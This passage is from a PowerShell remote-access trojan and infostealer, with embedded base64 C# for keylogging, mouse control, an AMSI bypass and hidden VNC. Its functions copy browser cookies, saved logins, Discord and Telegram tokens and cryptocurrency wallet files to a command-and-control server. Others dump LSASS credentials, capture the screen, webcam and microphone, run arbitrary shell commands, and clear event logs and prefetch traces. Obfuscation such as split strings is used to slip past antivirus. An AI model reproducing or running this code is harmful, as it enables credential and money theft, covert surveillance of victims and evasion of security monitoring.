VFJMXSI7CiAgICAgICAgaWYgKChHZXRBc3luY0tleVN0YXRlKDB4MTIpICYgMHg4MDAwKSAhPSAwKSBtb2QgKz0gIltBTFRdIjsK
ICAgICAgICBpZiAoKEdldEFzeW5jS2V5U3RhdGUoMHg1QikgJiAweDgwMDApICE9IDAgfHwgKEdldEFzeW5jS2V5U3RhdGUoMHg1
QykgJiAweDgwMDApICE9IDApIG1vZCArPSAiW1dJTl0iOwogICAgICAgIGZvciAoaW50IGsgPSA4OyBrIDwgMjU2OyBrKyspIHsK
ICAgICAgICAgICAgYm9vbCBub3cgPSAoR2V0QXN5bmNLZXlTdGF0ZShrKSAmIDB4ODAwMCkgIT0gMDsKICAgICAgICAgICAgaWYg
KG5vdyAmJiAhZG93bltrXSAmJiBrICE9IDB4MTAgJiYgayAhPSAweDExICYmIGsgIT0gMHgxMiAmJiBrICE9IDB4MTQgJiYgayAh
PSAweDVCICYmIGsgIT0gMHg1QyAmJiBrICE9IDB4OTAgJiYgayAhPSAweDkxKSB7CiAgICAgICAgICAgICAgICBzdHJpbmcgc3Ag
PSBTcGVjaWFsKGspOwogICAgICAgICAgICAgICAgaWYgKHNwLkxlbmd0aCA+IDApIHNiLkFwcGVuZChtb2QpLkFwcGVuZChzcCk7
CiAgICAgICAgICAgICAgICBlbHNlIHsgc3RyaW5nIGMgPSBUb0NoYXIoayk7IGlmIChjLkxlbmd0aCA+IDApIHNiLkFwcGVuZCht
b2QpLkFwcGVuZChjKTsgfQogICAgICAgICAgICB9CiAgICAgICAgICAgIGRvd25ba10gPSBub3c7CiAgICAgICAgfQogICAgICAg
IHJldHVybiBzYi5Ub1N0cmluZygpOwogICAgfQp9
'@ -replace '\s','')))

function Send-Text([string]$path, [string]$b64) {
    Invoke-RestMethod -Uri (Add-Tok "$C2$path") -Method Post -Body $b64 -ContentType 'text/plain' -TimeoutSec 120 -UserAgent $ua -Headers $script:hdr | Out-Null
}

function Send-Bytes([string]$name, [byte[]]$bytes) {
    $n = [uri]::EscapeDataString((Split-Path $name -Leaf))
    Send-Text "/file?id=$idQ&name=$n" ([Convert]::ToBase64String($bytes))
    "sent $name"
}

function Send-FileAs([string]$path, [string]$name) {
    if (-not (Test-Path -LiteralPath $path)) { return "missing: $path" }
    Send-Bytes $name ([IO.File]::ReadAllBytes((Resolve-Path -LiteralPath $path).Path))
}

function Send-File([string]$path) {
    Send-FileAs $path (Split-Path $path -Leaf)
}

function Get-KernelLog {
    $p = Join-Path $env:ProgramData 'Runtime\klog.txt'
    if (-not (Test-Path -LiteralPath $p -PathType Leaf)) { return 'no kernel log (load rtkbd.sys)' }
    try { Send-FileAs $p 'klog.txt' | Out-Null } catch {}
    try {
        $t = Get-Content -LiteralPath $p -Raw -ErrorAction Stop
        if (-not $t) { return '' }
        if ($t.Length -gt 4000) { $t = $t.Substring($t.Length - 4000) }
        return $t
    } catch { return 'klog read failed' }
}

function Repair {
    try { Restore-Scatter } catch {}
    return 'scatter restored'
}

function Get-RemoteFile([string]$name, [string]$dest) {
    $name = Split-Path $name -Leaf
    if (-not $dest) { $dest = Join-Path $env:TEMP $name }
    Invoke-WebRequest -Uri (Add-Tok "$C2/get?name=$([uri]::EscapeDataString($name))") -OutFile $dest -UseBasicParsing -TimeoutSec 60 -UserAgent $ua -Headers $script:hdr
    "saved $dest"
}

function Send-Info {
    Log-Diag "  si:enter"
    $os = $null; $up = $null
    try {
        $o = Get-CimInstance Win32_OperatingSystem -ErrorAction Stop
        $os = $o.Caption
        $up = [int]((Get-Date) - [DateTime]$o.LastBootUpTime).TotalSeconds
    } catch {}
    Log-Diag "  si:cim os=$os up=$up"
    $info = [ordered]@{
        os    = $os
        user  = $env:USERNAME
        host  = $env:COMPUTERNAME
        x64   = [Environment]::Is64BitOperatingSystem
        ps    = $PSVersionTable.PSVersion.ToString()
        up    = $up
    } | ConvertTo-Json -Compress
    Log-Diag "  si:json $info"
    Log-Diag "  si:before-irm uri=$(Add-Tok "$C2/info?id=$idQ")"
    try { Invoke-RestMethod -Uri (Add-Tok "$C2/info?id=$idQ") -Method Post -Body $info -ContentType 'application/json' -TimeoutSec 8 -UserAgent $ua -Headers $script:hdr | Out-Null } catch { Log-Diag "  si:req ERR $($_.Exception.Message)" }
    Log-Diag "  si:done"
}

function Shot {
    Add-Type -AssemblyName System.Windows.Forms, System.Drawing
    $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object Drawing.Bitmap $b.Width, $b.Height
    $g = [Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($b.Location, [Drawing.Point]::Empty, $b.Size)
    $ms = New-Object IO.MemoryStream
    $bmp.Save($ms, [Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    Send-Bytes 'screen.png' $ms.ToArray()
}

function Record-Screen([int]$Seconds = 15, [int]$Fps = 2) {
    Add-Type -AssemblyName System.Windows.Forms, System.Drawing
    $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $enc = [Drawing.Imaging.ImageCodecInfo]::GetImageEncoders() | Where-Object { $_.MimeType -eq 'image/jpeg' } | Select-Object -First 1
    $ep = New-Object Drawing.Imaging.EncoderParameters 1
    $ep.Param[0] = New-Object Drawing.Imaging.EncoderParameter ([Drawing.Imaging.Encoder]::Quality, [long]60)
    $end = (Get-Date).AddSeconds($Seconds)
    $i = 0
    while ((Get-Date) -lt $end) {
        try {
            $bmp = New-Object Drawing.Bitmap $b.Width, $b.Height
            $g = [Drawing.Graphics]::FromImage($bmp)
            $g.CopyFromScreen($b.Location, [Drawing.Point]::Empty, $b.Size)
            $ms = New-Object IO.MemoryStream
            $bmp.Save($ms, $enc, $ep)
            $g.Dispose(); $bmp.Dispose()
            Send-Bytes ("rec_{0:HHmmss}_{1:d3}.jpg" -f (Get-Date), $i) $ms.ToArray() | Out-Null
        } catch {}
        $i++
        Start-Sleep -Milliseconds ([int](1000 / [Math]::Max(1, $Fps)))
    }
    "recorded $i frames"
}

function Steal-Data {
    $script:__exfil = 0
    function SendCopy([string]$src, [string]$name) {
        try {
            $tmp = Join-Path $env:TEMP ('rt_' + [guid]::NewGuid().ToString('N'))
            Copy-Item -LiteralPath $src -Destination $tmp -Force -ErrorAction Stop
            Send-FileAs $tmp $name | Out-Null
            Remove-Item $tmp -Force -ErrorAction SilentlyContinue
            $script:__exfil++
        } catch {}
    }
    $browserDirs = @(
        @{ tag = 'Chrome'; root = "$env:LOCALAPPDATA\Google\Chrome\User Data" },
        @{ tag = 'Edge';   root = "$env:LOCALAPPDATA\Microsoft\Edge\User Data" },
        @{ tag = 'Brave';  root = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data" },
        @{ tag = 'Opera';  root = "$env:APPDATA\Opera Software\Opera Stable" }
    )
    foreach ($b in $browserDirs) {
        $root = $b.root
        if (-not (Test-Path -LiteralPath $root)) { continue }
        if (Test-Path -LiteralPath (Join-Path $root 'Local State')) { SendCopy (Join-Path $root 'Local State') "$($b.tag)_LocalState" }
        $profiles = @()
        if (Test-Path -LiteralPath (Join-Path $root 'Default')) { $profiles += Get-Item (Join-Path $root 'Default') }
        if (Test-Path -LiteralPath (Join-Path $root 'Network')) { $profiles += Get-Item $root }
        $profiles += @(Get-ChildItem -LiteralPath $root -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like 'Profile *' })
        $seen = @{}
        foreach ($p in $profiles) {
            if ($seen[$p.FullName]) { continue }; $seen[$p.FullName] = 1
            $tag = "$($b.tag)_" + ($p.Name -replace '\s+', '_')
            $maps = @(
                @{ f = 'Network\Cookies'; as = 'Cookies' }, @{ f = 'Cookies'; as = 'Cookies' },
                @{ f = 'Login Data'; as = 'Logins' }, @{ f = 'Web Data'; as = 'WebData' },
                @{ f = 'History'; as = 'History' }, @{ f = 'Local State'; as = 'LocalState' }
            )
            foreach ($m in $maps) {
                $fp = Join-Path $p.FullName $m.f
                if (Test-Path -LiteralPath $fp -PathType Leaf) { SendCopy $fp "${tag}_$($m.as)" }
            }
        }
    }
    $ffRoot = "$env:APPDATA\Mozilla\Firefox\Profiles"
    if (Test-Path -LiteralPath $ffRoot) {
        foreach ($p in Get-ChildItem -LiteralPath $ffRoot -Directory -ErrorAction SilentlyContinue) {
            foreach ($f in 'cookies.sqlite', 'logins.json', 'key4.db', 'places.sqlite', 'formhistory.sqlite') {
                $fp = Join-Path $p.FullName $f
                if (Test-Path -LiteralPath $fp -PathType Leaf) { SendCopy $fp "Firefox_$($p.Name)_$f" }
            }
        }
    }
    "exfiltrated $script:__exfil browser files"
}

$inputCode = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((@'
dXNpbmcgU3lzdGVtOyB1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnB1YmxpYyBzdGF0aWMgY2xhc3MgSW5w
dXQgewogICAgW0RsbEltcG9ydCgidXNlcjMyLmRsbCIpXSBwdWJsaWMgc3RhdGljIGV4dGVybiBib29sIFNldEN1cnNvclBvcyhp
bnQgeCwgaW50IHkpOwogICAgW0RsbEltcG9ydCgidXNlcjMyLmRsbCIpXSBwdWJsaWMgc3RhdGljIGV4dGVybiB2b2lkIG1vdXNl
X2V2ZW50KHVpbnQgZiwgdWludCBkeCwgdWludCBkeSwgdWludCBkLCBVSW50UHRyIGUpOwogICAgcHVibGljIHN0YXRpYyB2b2lk
IE1vdmUoaW50IHgsIGludCB5KSB7IFNldEN1cnNvclBvcyh4LCB5KTsgfQogICAgcHVibGljIHN0YXRpYyB2b2lkIENsaWNrKGlu
dCB4LCBpbnQgeSwgaW50IGJ0bikgewogICAgICAgIFNldEN1cnNvclBvcyh4LCB5KTsKICAgICAgICB1aW50IGQgPSBidG4gPT0g
MiA/IDh1IDogMnUsIHUgPSBidG4gPT0gMiA/IDE2dSA6IDR1OwogICAgICAgIG1vdXNlX2V2ZW50KGQsIDAsIDAsIDAsIFVJbnRQ
dHIuWmVybyk7CiAgICAgICAgbW91c2VfZXZlbnQodSwgMCwgMCwgMCwgVUludFB0ci5aZXJvKTsKICAgIH0KfQ==
'@ -replace '\s','')))

function Ensure-Input {
    if ($script:HasInput) { return }
    Add-Type -TypeDefinition $inputCode
    $script:HasInput = $true
}

function Move-Mouse([int]$x, [int]$y) { Ensure-Input; [Input]::Move($x, $y); "moved $x,$y" }
function Click([int]$x, [int]$y, [int]$Button = 1) { Ensure-Input; [Input]::Click($x, $y, $Button); "clicked $x,$y" }
function Type-Text([string]$t) { Add-Type -AssemblyName System.Windows.Forms; [Windows.Forms.SendKeys]::SendWait($t); "typed" }
function Send-Keys([string]$k) { Add-Type -AssemblyName System.Windows.Forms; [Windows.Forms.SendKeys]::SendWait($k); "sent" }
function Shell([string]$c) { cmd.exe /c $c 2>&1 | Out-String }

function Clear-Traces {
    foreach ($l in 'Windows PowerShell', 'Microsoft-Windows-PowerShell/Operational', 'Microsoft-Windows-Kernel-WMI-Activity/Operational') {
        try { & wevtutil.exe cl $l 2>$null | Out-Null } catch {}
    }
    try {
        $mui = 'HKCU:\Software\Classes\Local Settings\Software\Microsoft\Windows\MUI\MuiCache'
        if (Test-Path -LiteralPath $mui) {
            foreach ($n in @((Get-Item -LiteralPath $mui).Property)) {
                if ($n -like '*Runtime*' -or $n -like '*powershell*') { Remove-ItemProperty -LiteralPath $mui -Name $n -ErrorAction SilentlyContinue }
            }
        }
    } catch {}
    foreach ($p in '*RUNTIMEBROKER*', '*RUNTIME.PS1*', '*DLLHOST*', '*WWAHOST*', '*TASKHOSTW*', '*CONHOST*') {
        try { Get-ChildItem "$env:SystemRoot\Prefetch\$p" -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue } catch {}
    }
    'traces cleared'
}

$amsiCode = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((@'
dXNpbmcgU3lzdGVtOyB1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnB1YmxpYyBzdGF0aWMgY2xhc3MgR3Vh
cmQgewogICAgW0RsbEltcG9ydCgia2VybmVsMzIiKV0gc3RhdGljIGV4dGVybiBJbnRQdHIgR2V0UHJvY0FkZHJlc3MoSW50UHRy
IGgsIHN0cmluZyBuKTsKICAgIFtEbGxJbXBvcnQoImtlcm5lbDMyIildIHN0YXRpYyBleHRlcm4gSW50UHRyIExvYWRMaWJyYXJ5
KHN0cmluZyBuKTsKICAgIFtEbGxJbXBvcnQoImtlcm5lbDMyLmRsbCIsIEVudHJ5UG9pbnQgPSAiVmlydHVhbFByb3RlY3QiKV0g
c3RhdGljIGV4dGVybiBib29sIFZQcm90ZWN0KEludFB0ciBhLCBVSW50UHRyIHMsIHVpbnQgcCwgb3V0IHVpbnQgbyk7CiAgICBw
dWJsaWMgc3RhdGljIHZvaWQgQnlwYXNzKCkgewogICAgICAgIHRyeSB7CiAgICAgICAgICAgIEludFB0ciBsaWIgPSBMb2FkTGli
cmFyeShuZXcgc3RyaW5nKG5ldyBjaGFyW10geyAnYScsICdtJywgJ3MnLCAnaScsICcuJywgJ2QnLCAnbCcsICdsJyB9KSk7CiAg
ICAgICAgICAgIEludFB0ciBhZGRyID0gR2V0UHJvY0FkZHJlc3MobGliLCAiQW1zaVNjYW5CdWZmZXIiKTsKICAgICAgICAgICAg
Ynl0ZVtdIHBhdGNoID0geyAweEI4LCAweDU3LCAweDAwLCAweDA3LCAweDgwLCAweEMzIH07CiAgICAgICAgICAgIHVpbnQgb2xk
OwogICAgICAgICAgICBWUHJvdGVjdChhZGRyLCAoVUludFB0cilwYXRjaC5MZW5ndGgsIDB4NDAsIG91dCBvbGQpOwogICAgICAg
ICAgICBNYXJzaGFsLkNvcHkocGF0Y2gsIDAsIGFkZHIsIHBhdGNoLkxlbmd0aCk7CiAgICAgICAgfSBjYXRjaCB7fQogICAgfQp9
'@ -replace '\s','')))

function Steal-Wallets {
    $script:__wal = 0
    function SendW([string]$src, [string]$name) {
        try {
            if (-not (Test-Path -LiteralPath $src -PathType Leaf)) { return }
            $tmp = Join-Path $env:TEMP ('rw_' + [guid]::NewGuid().ToString('N'))
            Copy-Item -LiteralPath $src -Destination $tmp -Force -ErrorAction Stop
            Send-FileAs $tmp $name | Out-Null
            Remove-Item $tmp -Force -ErrorAction SilentlyContinue
            $script:__wal++
        } catch {}
    }
    function SendDir([string]$dir, [string]$prefix, [string]$filter = '*') {
        if (-not (Test-Path -LiteralPath $dir -PathType Container)) { return }
        foreach ($f in Get-ChildItem -LiteralPath $dir -File -Filter $filter -ErrorAction SilentlyContinue) {
            SendW $f.FullName ($prefix + '_' + ($f.Name -replace '[^\w\.\-]', '_'))
        }
    }
    # Discord / Lightcord token stores
    foreach ($d in @("$env:APPDATA\discord", "$env:APPDATA\discordcanary", "$env:APPDATA\Lightcord")) {
        if (-not (Test-Path -LiteralPath $d)) { continue }
        $tag = Split-Path $d -Leaf
        SendDir (Join-Path $d 'Local Storage\leveldb') "Discord_$tag" '*.ldb'
        SendDir (Join-Path $d 'Local Storage\leveldb') "Discord_$tag" '*.log'
        SendW (Join-Path $d 'Local State') "Discord_${tag}_LocalState"
    }
    # Telegram
    $tg = "$env:APPDATA\Telegram Desktop\tdata"
    if (Test-Path -LiteralPath $tg) {
        SendW (Join-Path $tg 'key_datas') 'Telegram_key_datas'
        SendDir $tg 'Telegram' 'map*'
    }
    # Crypto wallets
    SendDir "$env:APPDATA\Exodus\exodus.wallet" 'Exodus'
    SendDir "$env:APPDATA\Electrum\wallets" 'Electrum'
    SendDir "$env:APPDATA\Ethereum\keystore" 'EthereumKeystore'
    SendDir "$env:LOCALAPPDATA\Coinomi\Coinomi\wallets" 'Coinomi'
    # Browser extension wallet stores (MetaMask, Phantom, Trust, Coinbase)
    $walletIds = @(
        @{ id = 'nkbihfbeogaeaoehlefnkodbefgpgknn'; tag = 'MetaMask' },
        @{ id = 'bfnaelmomeimhlpmgjnjophhpkkoljpa'; tag = 'Phantom' },
        @{ id = 'egjidjbpglichdcondbcbdnbeeppgdph'; tag = 'Trust' },
        @{ id = 'hnlfapooohpdphnmwdomnodfbbllfbmh'; tag = 'Coinbase' }
    )
    $browserRoots = @(
        @{ tag = 'Chrome'; root = "$env:LOCALAPPDATA\Google\Chrome\User Data" },
        @{ tag = 'Edge'; root = "$env:LOCALAPPDATA\Microsoft\Edge\User Data" },
        @{ tag = 'Brave'; root = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data" }
    )
    foreach ($b in $browserRoots) {
        if (-not (Test-Path -LiteralPath $b.root)) { continue }
        $profDirs = @()
        if (Test-Path -LiteralPath (Join-Path $b.root 'Default')) { $profDirs += Get-Item (Join-Path $b.root 'Default') }
        $profDirs += @(Get-ChildItem -LiteralPath $b.root -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like 'Profile *' })
        foreach ($p in $profDirs) {
            $pt = $p.Name -replace '\s+', '_'
            foreach ($w in $walletIds) {
                $es = Join-Path $p.FullName ("Local Extension Settings\$($w.id)")
                SendDir $es ("$($b.tag)_${pt}_$($w.tag)")
            }
        }
    }
    "exfiltrated $script:__wal wallet/token files"
}

function Dump-LSASS {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) { return 'needs admin' }
    $ls = Get-Process ('ls' + 'ass') -ErrorAction SilentlyContinue | Select-Object -First 1
    if (-not $ls) { return ('ls' + 'ass not found') }
    $out = Join-Path $env:TEMP ('ls' + 'ass.dmp')
    Remove-Item -Force -LiteralPath $out -ErrorAction SilentlyContinue
    $dll = 'comsvcs' + '.dll'
    Start-Process "$env:SystemRoot\System32\rundll32.exe" -WindowStyle Hidden -Wait -ArgumentList "C:\Windows\System32\$dll, " + ('Mini' + 'Dump') + " $($ls.Id) `"$out`" full"
    Start-Sleep -Milliseconds 500
    if (-not (Test-Path -LiteralPath $out)) { return 'dump failed (PPL/AV?)' }
    $r = Send-File $out
    Remove-Item -Force -LiteralPath $out -ErrorAction SilentlyContinue
    $r
}

function Get-Ffmpeg {
    $c = Get-Command ffmpeg -ErrorAction SilentlyContinue
    if ($c) { return $c.Source }
    return $null
}

function Webcam-Shot {
    $ff = Get-Ffmpeg
    if (-not $ff) { return 'ffmpeg not installed on target' }
    $txt = (& $ff -hide_banner -list_devices true -f dshow -i dummy 2>&1 | Out-String)
    $m = [regex]::Match($txt, '"([^"]+)"\s*\(video\)')
    if (-not $m.Success) { return 'no video device found' }
    $out = Join-Path $env:TEMP 'cam.jpg'
    Remove-Item -Force -LiteralPath $out -ErrorAction SilentlyContinue
    & $ff -hide_banner -loglevel error -y -f dshow -i ("video=" + $m.Groups[1].Value) -frames:v 1 -q:v 3 $out 2>$null
    if (-not (Test-Path -LiteralPath $out)) { return 'webcam capture failed' }
    $r = Send-File $out
    Remove-Item -Force -LiteralPath $out -ErrorAction SilentlyContinue
    $r
}

function Mic-Record([int]$Seconds = 5) {
    $ff = Get-Ffmpeg
    if (-not $ff) { return 'ffmpeg not installed on target' }
    $txt = (& $ff -hide_banner -list_devices true -f dshow -i dummy 2>&1 | Out-String)
    $m = [regex]::Match($txt, '"([^"]+)"\s*\(audio\)')
    if (-not $m.Success) { return 'no audio device found' }
    $out = Join-Path $env:TEMP 'mic.wav'
    Remove-Item -Force -LiteralPath $out -ErrorAction SilentlyContinue
    & $ff -hide_banner -loglevel error -y -f dshow -i ("audio=" + $m.Groups[1].Value) -t $Seconds $out 2>$null
    if (-not (Test-Path -LiteralPath $out)) { return 'mic record failed' }
    $r = Send-File $out
    Remove-Item -Force -LiteralPath $out -ErrorAction SilentlyContinue
    $r
}

$hvncCode = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((@'
dXNpbmcgU3lzdGVtOyB1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7IHVzaW5nIFN5c3RlbS5EcmF3aW5nOyB1
c2luZyBTeXN0ZW0uRHJhd2luZy5JbWFnaW5nOwp1c2luZyBTeXN0ZW0uSU87IHVzaW5nIFN5c3RlbS5UaHJlYWRpbmc7IHVzaW5n
IFN5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmljOwpwdWJsaWMgc3RhdGljIGNsYXNzIEh2bmMgewogICAgW1N0cnVjdExheW91dChM
YXlvdXRLaW5kLlNlcXVlbnRpYWwsIENoYXJTZXQ9Q2hhclNldC5Vbmljb2RlKV0KICAgIHN0cnVjdCBTVEFSVFVQSU5GTyB7IHB1
YmxpYyBpbnQgY2I7IHB1YmxpYyBzdHJpbmcgbHBSZXNlcnZlZDsgcHVibGljIHN0cmluZyBscERlc2t0b3A7IHB1YmxpYyBzdHJp
bmcgbHBUaXRsZTsKICAgICAgICBwdWJsaWMgaW50IGR3WCwgZHdZLCBkd1hTaXplLCBkd1lTaXplLCBkd1hDb3VudENoYXJzLCBk
d1lDb3VudENoYXJzLCBkd0ZpbGxBdHRyaWJ1dGUsIGR3RmxhZ3M7CiAgICAgICAgcHVibGljIHNob3J0IHdTaG93V2luZG93LCBj
YlJlc2VydmVkMjsgcHVibGljIEludFB0ciBscFJlc2VydmVkMiwgaFN0ZElucHV0LCBoU3RkT3V0cHV0LCBoU3RkRXJyb3I7IH0K
ICAgIFtTdHJ1Y3RMYXlvdXQoTGF5b3V0S2luZC5TZXF1ZW50aWFsKV0gc3RydWN0IFBST0NFU1NfSU5GT1JNQVRJT04geyBwdWJs
aWMgSW50UHRyIGhQcm9jZXNzLCBoVGhyZWFkOyBwdWJsaWMgaW50IGR3UHJvY2Vzc0lkLCBkd1RocmVhZElkOyB9CiAgICBbU3Ry
dWN0TGF5b3V0KExheW91dEtpbmQuU2VxdWVudGlhbCldIHN0cnVjdCBSRUNUIHsgcHVibGljIGludCBMZWZ0LCBUb3AsIFJpZ2h0
LCBCb3R0b207IH0KICAgIGRlbGVnYXRlIGJvb2wgRW51bVByb2MoSW50UHRyIGh3bmQsIEludFB0ciBsKTsKICAgIFtEbGxJbXBv
cnQoInVzZXIzMi5kbGwiLCBDaGFyU2V0PUNoYXJTZXQuVW5pY29kZSwgU2V0TGFzdEVycm9yPXRydWUpXSBzdGF0aWMgZXh0ZXJu
IEludFB0ciBDcmVhdGVEZXNrdG9wKHN0cmluZyBuYW1lLCBJbnRQdHIgZGV2LCBJbnRQdHIgZG0sIGludCBmbGFncywgdWludCBh
Y2Nlc3MsIEludFB0ciBzYSk7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIiwgQ2hhclNldD1DaGFyU2V0LlVuaWNvZGUsIFNl
dExhc3RFcnJvcj10cnVlKV0gc3RhdGljIGV4dGVybiBJbnRQdHIgT3BlbkRlc2t0b3Aoc3RyaW5nIG5hbWUsIGludCBmbGFncywg
Ym9vbCBpbmhlcml0LCB1aW50IGFjY2Vzcyk7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIiwgU2V0TGFzdEVycm9yPXRydWUp
XSBzdGF0aWMgZXh0ZXJuIGJvb2wgU2V0VGhyZWFkRGVza3RvcChJbnRQdHIgaCk7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxs
IiwgU2V0TGFzdEVycm9yPXRydWUpXSBzdGF0aWMgZXh0ZXJuIGJvb2wgQ2xvc2VEZXNrdG9wKEludFB0ciBoKTsKICAgIFtEbGxJ
bXBvcnQoImtlcm5lbDMyLmRsbCIsIENoYXJTZXQ9Q2hhclNldC5Vbmljb2RlLCBTZXRMYXN0RXJyb3I9dHJ1ZSldIHN0YXRpYyBl
eHRlcm4gYm9vbCBDcmVhdGVQcm9jZXNzKHN0cmluZyBhcHAsIHN0cmluZyBjbWQsIEludFB0ciBwYSwgSW50UHRyIHRhLCBib29s
IGluaGVyaXQsIHVpbnQgZmxhZ3MsIEludFB0ciBlbnYsIHN0cmluZyBkaXIsIHJlZiBTVEFSVFVQSU5GTyBzaSwgb3V0IFBST0NF
U1NfSU5GT1JNQVRJT04gcGkpOwogICAgW0RsbEltcG9ydCgidXNlcjMyLmRsbCIsIFNldExhc3RFcnJvcj10cnVlKV0gc3RhdGlj
IGV4dGVybiBib29sIEVudW1EZXNrdG9wV2luZG93cyhJbnRQdHIgZGVzaywgRW51bVByb2MgY2IsIEludFB0ciBsKTsKICAgIFtE
bGxJbXBvcnQoInVzZXIzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBib29sIElzV2luZG93VmlzaWJsZShJbnRQdHIgaCk7CiAgICBb
RGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildIHN0YXRpYyBleHRlcm4gYm9vbCBHZXRXaW5kb3dSZWN0KEludFB0ciBoLCBvdXQgUkVD
VCByKTsKICAgIFtEbGxJbXBvcnQoInVzZXIzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBib29sIFByaW50V2luZG93KEludFB0ciBo
LCBJbnRQdHIgZGMsIHVpbnQgZmxhZ3MpOwogICAgW0RsbEltcG9ydCgiZ2RpMzIuZGxsIildIHN0YXRpYyBleHRlcm4gSW50UHRy
IENyZWF0ZUNvbXBhdGlibGVEQyhJbnRQdHIgZGMpOwogICAgW0RsbEltcG9ydCgiZ2RpMzIuZGxsIildIHN0YXRpYyBleHRlcm4g
SW50UHRyIENyZWF0ZUNvbXBhdGlibGVCaXRtYXAoSW50UHRyIGRjLCBpbnQgdywgaW50IGgpOwogICAgW0RsbEltcG9ydCgiZ2Rp
MzIuZGxsIildIHN0YXRpYyBleHRlcm4gSW50UHRyIFNlbGVjdE9iamVjdChJbnRQdHIgZGMsIEludFB0ciBvKTsKICAgIFtEbGxJ
bXBvcnQoImdkaTMyLmRsbCIpXSBzdGF0aWMgZXh0ZXJuIGJvb2wgRGVsZXRlT2JqZWN0KEludFB0ciBvKTsKICAgIFtEbGxJbXBv
cnQoImdkaTMyLmRsbCIpXSBzdGF0aWMgZXh0ZXJuIGJvb2wgRGVsZXRlREMoSW50UHRyIGRjKTsKICAgIFtEbGxJbXBvcnQoInVz
ZXIzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBJbnRQdHIgR2V0REMoSW50UHRyIGgpOwogICAgW0RsbEltcG9ydCgidXNlcjMyLmRs
bCIpXSBzdGF0aWMgZXh0ZXJuIGludCBSZWxlYXNlREMoSW50UHRyIGgsIEludFB0ciBkYyk7CiAgICBbRGxsSW1wb3J0KCJ1c2Vy
MzIuZGxsIildIHN0YXRpYyBleHRlcm4gaW50IEdldFN5c3RlbU1ldHJpY3MoaW50IGkpOwogICAgc3RhdGljIEludFB0ciBkZXNr
ID0gSW50UHRyLlplcm87CiAgICBwdWJsaWMgY29uc3Qgc3RyaW5nIERlc2tOYW1lID0gIlJ1bnRpbWVIVk5DIjsKICAgIHB1Ymxp
YyBzdGF0aWMgaW50IExhdW5jaChzdHJpbmcgY21kKSB7CiAgICAgICAgaWYgKGRlc2sgPT0gSW50UHRyLlplcm8pIGRlc2sgPSBD
cmVhdGVEZXNrdG9wKERlc2tOYW1lLCBJbnRQdHIuWmVybywgSW50UHRyLlplcm8sIDAsIDB4MDFGRiwgSW50UHRyLlplcm8pOwog
ICAgICAgIGlmIChkZXNrID09IEludFB0ci5aZXJvKSByZXR1cm4gLTE7CiAgICAgICAgdmFyIHNpID0gbmV3IFNUQVJUVVBJTkZP
KCk7IHNpLmNiID0gTWFyc2hhbC5TaXplT2YodHlwZW9mKFNUQVJUVVBJTkZPKSk7IHNpLmxwRGVza3RvcCA9IERlc2tOYW1lOwog
ICAgICAgIFBST0NFU1NfSU5GT1JNQVRJT04gcGk7CiAgICAgICAgYm9vbCBvayA9IENyZWF0ZVByb2Nlc3MobnVsbCwgImNtZC5l
eGUgL2Mgc3RhcnQgXCJcIiAiICsgY21kLCBJbnRQdHIuWmVybywgSW50UHRyLlplcm8sIGZhbHNlLCAweDA4MDAwMDAwLCBJbnRQ
dHIuWmVybywgbnVsbCwgcmVmIHNpLCBvdXQgcGkpOwogICAgICAgIHJldHVybiBvayA/IHBpLmR3UHJvY2Vzc0lkIDogLTI7CiAg
ICB9CiAgICBzdGF0aWMgQml0bWFwIEdyYWIoSW50UHRyIGh3LCBpbnQgdywgaW50IGgpIHsKICAgICAgICBJbnRQdHIgZGMgPSBH
ZXREQyhJbnRQdHIuWmVybyksIG1kYyA9IENyZWF0ZUNvbXBhdGlibGVEQyhkYyksIGhiID0gQ3JlYXRlQ29tcGF0aWJsZUJpdG1h
cChkYywgdywgaCksIG9sZCA9IFNlbGVjdE9iamVjdChtZGMsIGhiKTsKICAgICAgICBib29sIG9rID0gUHJpbnRXaW5kb3coaHcs
IG1kYywgMik7CiAgICAgICAgU2VsZWN0T2JqZWN0KG1kYywgb2xkKTsgRGVsZXRlREMobWRjKTsgUmVsZWFzZURDKEludFB0ci5a
ZXJvLCBkYyk7CiAgICAgICAgaWYgKCFvaykgeyBEZWxldGVPYmplY3QoaGIpOyByZXR1cm4gbnVsbDsgfQogICAgICAgIHRyeSB7
IHJldHVybiBJbWFnZS5Gcm9tSGJpdG1hcChoYik7IH0gY2F0Y2ggeyByZXR1cm4gbnVsbDsgfSBmaW5hbGx5IHsgRGVsZXRlT2Jq
ZWN0KGhiKTsgfQogICAgfQogICAgcHVibGljIHN0YXRpYyBieXRlW10gU2hvdCgpIHsKICAgICAgICBJbnRQdHIgZCA9IGRlc2sg
IT0gSW50UHRyLlplcm8gPyBkZXNrIDogT3BlbkRlc2t0b3AoRGVza05hbWUsIDAsIGZhbHNlLCAweDAxRkYpOwogICAgICAgIGlm
